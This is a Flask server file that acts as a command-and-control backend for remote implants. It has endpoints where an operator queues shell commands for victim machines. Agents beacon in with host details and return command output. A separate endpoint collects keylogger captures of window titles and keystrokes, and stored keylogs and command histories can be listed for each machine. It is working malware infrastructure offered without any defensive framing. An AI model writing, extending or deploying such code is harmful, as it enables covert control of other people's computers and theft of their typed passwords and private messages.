from flask import Flask, jsonify, request

from .services import (
    get_all_machines,
    get_command_history,
    get_machine,
    get_keylogs,
    pop_queued_command,
    queue_agent_command,
    record_agent_beacon,
    record_keylog,
    record_result,
)

app = Flask(__name__)

@app.after_request
def add_cors_headers(response):
    origin = request.headers.get('Origin')
    allowed_origins = [
        'http://localhost:3000',
        'http://localhost:5173',
        'https://agent-interaction-ui-5bo7.bolt.host'
    ]

    if origin and (origin in allowed_origins or origin.startswith('http://localhost')):
        response.headers['Access-Control-Allow-Origin'] = origin
        response.headers['Access-Control-Allow-Credentials'] = 'true'
        response.headers['Access-Control-Allow-Methods'] = 'GET, POST, OPTIONS, PUT, DELETE'
        response.headers['Access-Control-Allow-Headers'] = 'Content-Type, Authorization'
    return response

@app.route('/api/v1/<path:path>', methods=['OPTIONS'])
def handle_preflight(path):
    return '', 200

@app.route('/api/v1/agents/command', methods=['POST'])
def queue_command():
    data = request.get_json(silent=True) or {}
    agent_id = data.get('agent_id')
    commande = data.get('commande')

    if not agent_id or not commande:
        return jsonify({'status': 'error', 'message': 'agent_id and commande are required'}), 400

    queue_agent_command(agent_id, commande)
    return jsonify({'status': 'success', 'message': 'Command queued'}), 200

@app.route('/api/v1/agents/beacon', methods=['POST'])
def agent_beacon():
    data = request.get_json(silent=True) or {}
    if not data:
        return jsonify({'status': 'error', 'message': 'No data'}), 400

    agent_id = data.get('id')
    hostname = data.get('hostname')
    mac = data.get('mac')
    os_ver = data.get('os')
    arch = data.get('arch')
    ip_address = data.get('ip')

    if not agent_id:
        return jsonify({'status': 'error', 'message': 'id is required'}), 400

    record_agent_beacon(agent_id, hostname, mac, os_ver, arch, ip_address or '')
    commande = pop_queued_command(agent_id)
    task_id = f'task-{int(__import__("time").time())}' if commande else None

    return jsonify({
        'status': 'success',
        'message': 'Beacon received',
        'commande': commande,
        'task_id': task_id,
    }), 200

@app.route('/api/v1/agents/response', methods=['POST'])
def receive_command_result():
    data = request.get_json(silent=True) or {}
    agent_id = data.get('agent_id')
    task_id = data.get('task_id')
    output = data.get('output')
    commande = data.get('commande', '')

    if not agent_id:
        return jsonify({'status': 'error', 'message': 'agent_id is required'}), 400

    record_result(agent_id, task_id, output, commande)
    return jsonify({'status': 'success', 'message': 'Result received'}), 200

@app.route('/api/v1/agents/keylog', methods=['POST'])
def receive_keylog():
    # 1. Inspecter la chaîne brute reçue
    print("[DEBUG] Data brute :", request.data)
    
    data = request.get_json(silent=True) or {}
    
    print("[DEBUG] JSON parsé :", data)

    agent_id = data.get('agent_id')
    fenetre = data.get('fenetre', '')
    touches = data.get('touches', '')

    if not agent_id:
        return jsonify({'status': 'error', 'message': 'agent_id is required'}), 400

    record_keylog(agent_id, fenetre, touches)
    return jsonify({'status': 'success', 'message': 'Keylog recorded'}), 200

@app.route('/api/v1/machines', methods=['GET'])
def list_machines():
    machines = get_all_machines()
    return jsonify({'machines': machines}), 200

@app.route('/api/v1/machines/<agent_id>', methods=['GET'])
def machine_details(agent_id):
    machine = get_machine(agent_id)
    if not machine:
        return jsonify({'status': 'error', 'message': 'Machine not found'}), 404
    history = get_command_history(agent_id)
    keylogs = get_keylogs(agent_id)
    return jsonify({'machine': machine, 'history': history, 'keylogs': keylogs}), 200

@app.route('/api/v1/machines/<agent_id>/commands', methods=['GET'])
def machine_commands(agent_id):
    history = get_command_history(agent_id)
    return jsonify({'history': history}), 200
